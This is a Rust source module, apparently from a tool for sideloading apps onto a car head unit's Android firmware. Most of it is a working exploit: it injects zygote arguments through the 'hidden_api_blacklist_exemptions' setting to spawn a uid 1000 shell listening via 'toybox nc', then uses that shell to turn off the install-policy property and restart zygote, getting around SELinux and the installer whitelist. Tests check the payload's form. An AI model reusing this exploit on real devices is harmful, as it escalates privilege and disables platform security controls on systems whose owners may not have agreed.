//! Preparing the firmware's installer: the payload, the commands that plant
//! it and ask the shell it raises, and the two settings that say whether it
//! worked.
//!
//! These are the two operations the **Prepare for installation** card names:
//!
//! - **Android settings** — `hidden_api_blacklist_exemptions`, the setting the
//!   firmware itself carries. The system server hands its value to zygote, and
//!   zygote reads the argument list that follows it. Planting a payload there
//!   raises a separate process as uid 1000 (`u:r:system_app:s0`) listening on
//!   a local port: a shell that may write system properties. Nothing about the
//!   payload replaces the application that triggered it, and nothing it runs
//!   outlives the head unit's next start.
//! - **Install policy** — `sys.config.app_install_disabled`, the property the
//!   package manager reads at its own startup. While it reads `true` the
//!   firmware checks both the ADB whitelist and the allowed installer, and
//!   answers `not support adb install <package>`; setting it to `false`
//!   switches both checks off. The property belongs to the system context, so
//!   an ordinary ADB shell (uid 2000, `u:r:shell:s0`) is refused by SELinux —
//!   which is the whole reason the setting above is planted first.
//!
//! Nothing here is a file on the head unit. The pass is commands the program
//! feeds, and the raised shell is fed through the stdin of one `toybox nc`:
//! `plant` is one command whose multi-line payload travels as escape sequences,
//! and `session` is the four lines that shell receives.
//!
//! What the payload fixes, from the recipe that proved itself on the car:
//! `--runtime-flags=2049`, the value the firmware's own tool uses; no `exec` of
//! the triggered application, which once left the screen black after a restart;
//! and a listener as the only thing it runs.
//!
//! A successful pass ends with `ctl.restart zygote`, after the read-back rather
//! than before: it applies what was written, and a restart that does not answer
//! has not un-written the policy or the removal. The restart also drops USB back
//! to Host, which is why the workflow restores Device afterwards. A pass that
//! failed does not restart the framework.

/// What the setting that carries the payload holds.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum SettingState {
    /// The setting reads `null`.
    Clean,
    /// The setting holds the payload this program plants.
    Ours,
    /// The setting holds another value, or could not be read. It is not ours
    /// to delete.
    Foreign,
}

#[derive(Clone, Debug, PartialEq, Eq)]
pub enum Unlock {
    /// The property already read `false`: nothing was planted and nothing
    /// changed on the head unit.
    Ready,
    /// The property was set to `false` through the raised shell, and the
    /// setting was read back as `null`.
    Unlocked,
    /// The policy already read `false`; the setting left armed by an earlier
    /// pass was removed and read back as `null`.
    Cleaned,
    /// The policy already read `false`, but the setting holds a value this
    /// program did not write. It was left untouched.
    Foreign,
    /// A cleanup was confirmed, but the policy changed before it ran. Nothing
    /// was planted and nothing was removed.
    PolicyChanged,
    /// The policy is off and the setting is clean, but the framework restart
    /// was refused. Nothing is left changed except the policy itself.
    RestartRefused,
    /// A restart-only retry sent the framework restart after the policy and
    /// setting were proved clean.
    Restarted,
    /// The property did not change. The text is what the head unit said, which
    /// is the whole point: a preparation that failed has to name itself.
    Blocked {
        /// Whether the policy read `false` afterwards. A pass that switched it
        /// and then left the payload armed failed one operation, not both.
        policy: bool,
        /// Whether the payload was still armed in the setting afterwards, which
        /// is the state zygote would replay at the next start.
        armed: bool,
        /// What the head unit printed that explains the refusal.
        reason: String,
    },
}

impl std::fmt::Display for Unlock {
    fn fmt(&self, formatter: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        match self {
            Self::Ready => formatter.write_str("the installer checks were already off"),
            Self::Unlocked => formatter.write_str("the installer checks are off"),
            Self::Cleaned => formatter.write_str("the payload left by an earlier pass was removed"),
            Self::Foreign => {
                formatter.write_str("the firmware setting holds a value this program did not write")
            }
            Self::PolicyChanged => {
                formatter.write_str("the install policy changed while the cleanup was confirmed")
            }
            Self::RestartRefused => {
                formatter.write_str("the framework restart was refused after a clean pass")
            }
            Self::Restarted => {
                formatter.write_str("the framework restart was sent after a clean pass")
            }
            Self::Blocked { reason, armed, .. } => {
                write!(formatter, "the installer checks are still on: {reason}")?;
                if *armed {
                    formatter.write_str(", and the payload is still armed")?;
                }
                Ok(())
            }
        }
    }
}

/// The setting whose value zygote turns into an argument list — the card's
/// **Android settings** operation.
pub const SETTING: &str = "hidden_api_blacklist_exemptions";

/// The property the package manager reads at its own startup — the card's
/// **Install policy** operation.
pub const PROPERTY: &str = "sys.config.app_install_disabled";

/// The value of that property which switches the installer checks off.
pub const PROPERTY_OFF: &str = "false";

/// The last line of the second recipe, and of the pass: `setprop` answers
/// nothing, so a head unit told to restart its framework is told once and the
/// read-back above it is what decides.
pub const RESTART_ZYGOTE: [&str; 3] = ["setprop", "ctl.restart", "zygote"];

/// The commands fed to the already raised system shell for the restart. The
/// ordinary ADB shell is refused `ctl.*`; the uid 1000 shell is not.
pub fn restart_session() -> String {
    format!("{}\nexit\n", RESTART_ZYGOTE.join(" "))
}

/// Where the raised system shell listens. The head unit's shell is refused a
/// write to the install property, so the payload makes zygote start a shell as
/// uid 1000 that listens here, and the program connects to it.
pub const PORT: &str = "4321";

/// The payload: a listener as uid 1000, and nothing else. It is one argument of
/// one `settings put`, so the quoting is the program's and not a shell's.
///
/// The second line is the argument count zygote reads next, and it counts the
/// options below it: `--runtime-args` through the `--invoke-with` command.
pub fn payload() -> String {
    [
        "LClass1;->method1(",
        "10",
        "--runtime-args",
        "--setuid=1000",
        "--setgid=1000",
        "--runtime-flags=2049",
        "--mount-external-full",
        "--setgroups=3003",
        "--nice-name=runnetcat",
        "--seinfo=platform:targetSdkVersion=30:complete",
        "--invoke-with",
        &format!("toybox nc -s 127.0.0.1 -p {PORT} -L /system/bin/sh -l;"),
    ]
    .join("\n")
}

/// The plant as one command: the payload's lines are escapes the head unit's
/// `printf` turns back into newlines, because a command line cannot carry
/// them and a value that arrives flattened is a different value.
pub fn plant() -> String {
    // The substitution must stay one argument. Unquoted, the shell word-splits
    // the multi-line value on its spaces and newlines, and `settings put` then
    // rejects the broken argument list.
    format!(
        "settings put global {SETTING} \"$(printf '{}')\"",
        payload().replace("\n", "\\n")
    )
}

/// Whether a value read back from [`SETTING`] is the payload this program
/// plants. A different value belongs to somebody else and is never deleted by
/// the cleanup.
pub fn is_our_payload(value: &str) -> bool {
    value == payload()
}

/// The commands fed to the raised shell, one per line, on the stdin of the
/// `toybox nc` that connects to it. `id` first so the log shows uid=1000, the
/// property written and read back in the same session, and `exit` so the
/// connection closes instead of holding the call until its timeout.
pub fn session() -> String {
    format!("id\nsetprop {PROPERTY} {PROPERTY_OFF}\ngetprop {PROPERTY}\nexit\n")
}

/// The connection to the raised shell: `toybox nc -w 10 127.0.0.1 4321`. The
/// timeout bounds a listener that accepted and never answered; a listener that
/// is not there at all is refused at once, and the read-back reports it.
pub fn connect() -> Vec<String> {
    [
        "toybox".to_owned(),
        "nc".to_owned(),
        "-w".to_owned(),
        "10".to_owned(),
        "127.0.0.1".to_owned(),
        PORT.to_owned(),
    ]
    .to_vec()
}

#[cfg(test)]
mod tests {
    #![expect(
        clippy::expect_used,
        reason = "a test reports a problem by panicking, and expect is the shortest way to say which assertion failed"
    )]
    use super::*;
    use anyhow::Result;

    /// The flags that once left the screen black are the ones the payload must
    /// not grow again: they reach zygote with every application start, so a
    /// wrong value is a wrong value on every boot.
    #[test]
    fn the_payload_raises_a_listener_with_the_firmware_flags() {
        let payload = payload();
        assert!(payload.contains("--runtime-flags=2049"), "{payload}");
        assert!(!payload.contains("43267"), "{payload}");
        assert!(
            payload.contains(&format!("toybox nc -s 127.0.0.1 -p {PORT} -L")),
            "{payload}"
        );
        // The listener is a system process, which is the only reason for it.
        assert!(payload.contains("--setuid=1000"), "{payload}");
        assert!(payload.contains("--setgid=1000"), "{payload}");
    }

    /// A payload that runs the triggered application hands zygote a pid the
    /// activity manager never asked for. The listener is the whole job.
    #[test]
    fn the_payload_never_runs_the_application_it_triggered() {
        let payload = payload();
        for forbidden in ["exec", "boot.sh", "app_process", "ActivityThread"] {
            assert!(
                !payload.contains(forbidden),
                "the payload must not run {forbidden}: {payload}"
            );
        }
    }

    /// The argument count on the second line is what zygote reads next, so a
    /// new option in the payload has to be counted.
    #[test]
    fn the_payload_counts_its_own_arguments() -> Result<()> {
        let payload = payload();
        let payload: Vec<&str> = payload.lines().collect();
        let declared: usize = payload[1]
            .parse()
            .map_err(|error| anyhow::anyhow!("the argument count is not a number: {error}"))?;
        // The count includes the `--invoke-with` command itself.
        let options = payload.len() - 2;
        assert_eq!(
            declared, options,
            "the payload declares {declared} of {options}"
        );
        assert!(
            payload
                .last()
                .is_some_and(|line| line.starts_with("toybox nc")),
            "{payload:?}"
        );
        Ok(())
    }

    /// The payload is one argument of one `settings put`, so a quote inside it
    /// would end the value early and the shell would parse the rest.
    #[test]
    fn the_payload_survives_being_one_quoted_argument() {
        let payload = payload();
        assert!(!payload.contains('\''), "a quote ends the value: {payload}");
        assert!(
            !payload.contains('"'),
            "a double quote is not quoted: {payload}"
        );
        assert!(
            !payload.contains("$"),
            "an expansion would be read by the shell: {payload}"
        );
    }

    /// The substitution that expands the payload has to stay quoted: an
    /// unquoted one is word-split by the head unit's shell, and `settings put`
    /// rejects the resulting argument list.
    #[test]
    fn the_plant_keeps_the_substitution_as_one_argument() {
        let command = plant();
        assert!(
            command.contains("\"$(printf '"),
            "the substitution is unquoted: {command}"
        );
        assert!(
            command.ends_with("')\""),
            "the substitution is not closed as one argument: {command}"
        );
    }

    /// The session fed to the raised shell proves its identity first, writes
    /// the property, reads it back in the same connection, and closes it: a
    /// session left open holds the call until its timeout.
    #[test]
    fn the_session_proves_the_identity_and_closes() {
        let fed = session();
        let lines: Vec<&str> = fed.lines().collect();
        assert_eq!(lines.first(), Some(&"id"));
        let write = format!("setprop {PROPERTY} {PROPERTY_OFF}");
        let read = format!("getprop {PROPERTY}");
        assert!(lines.contains(&write.as_str()), "{lines:?}");
        assert!(lines.contains(&read.as_str()), "{lines:?}");
        assert_eq!(lines.last(), Some(&"exit"));
        assert!(session().ends_with('\n'), "the last line needs one");
    }

    /// The connection is bounded and on the loopback: a listener that is not
    /// there is refused at once, and one that answers never holds the call
    /// longer than the timeout.
    #[test]
    fn the_connection_is_bounded_and_on_the_loopback() {
        let command = connect();
        assert_eq!(command[0], "toybox");
        assert_eq!(command[1], "nc");
        assert_eq!(command[2], "-w");
        assert_eq!(command[4], "127.0.0.1");
        assert_eq!(command[5], PORT);
        let timeout: u32 = command[3]
            .parse()
            .expect("the timeout is a number of seconds");
        assert!(
            (5..=30).contains(&timeout),
            "the timeout bounds a stalled session: {command:?}"
        );
    }

    /// Only the exact payload this program plants is ours to delete; a foreign
    /// value is never treated as one.
    #[test]
    fn only_the_planted_payload_is_ours() {
        assert!(is_our_payload(&payload()));
        assert!(!is_our_payload("null"));
        assert!(!is_our_payload("someone-else"));
    }

    /// The property and the setting are what the program reads back, so the
    /// names the pass writes and the names the verdict reads cannot drift.
    #[test]
    fn the_names_the_pass_writes_are_the_names_read_back() {
        assert_eq!(SETTING, "hidden_api_blacklist_exemptions");
        assert_eq!(PROPERTY, "sys.config.app_install_disabled");
        assert_eq!(PROPERTY_OFF, "false");
        assert_eq!(PORT, "4321");
    }
}
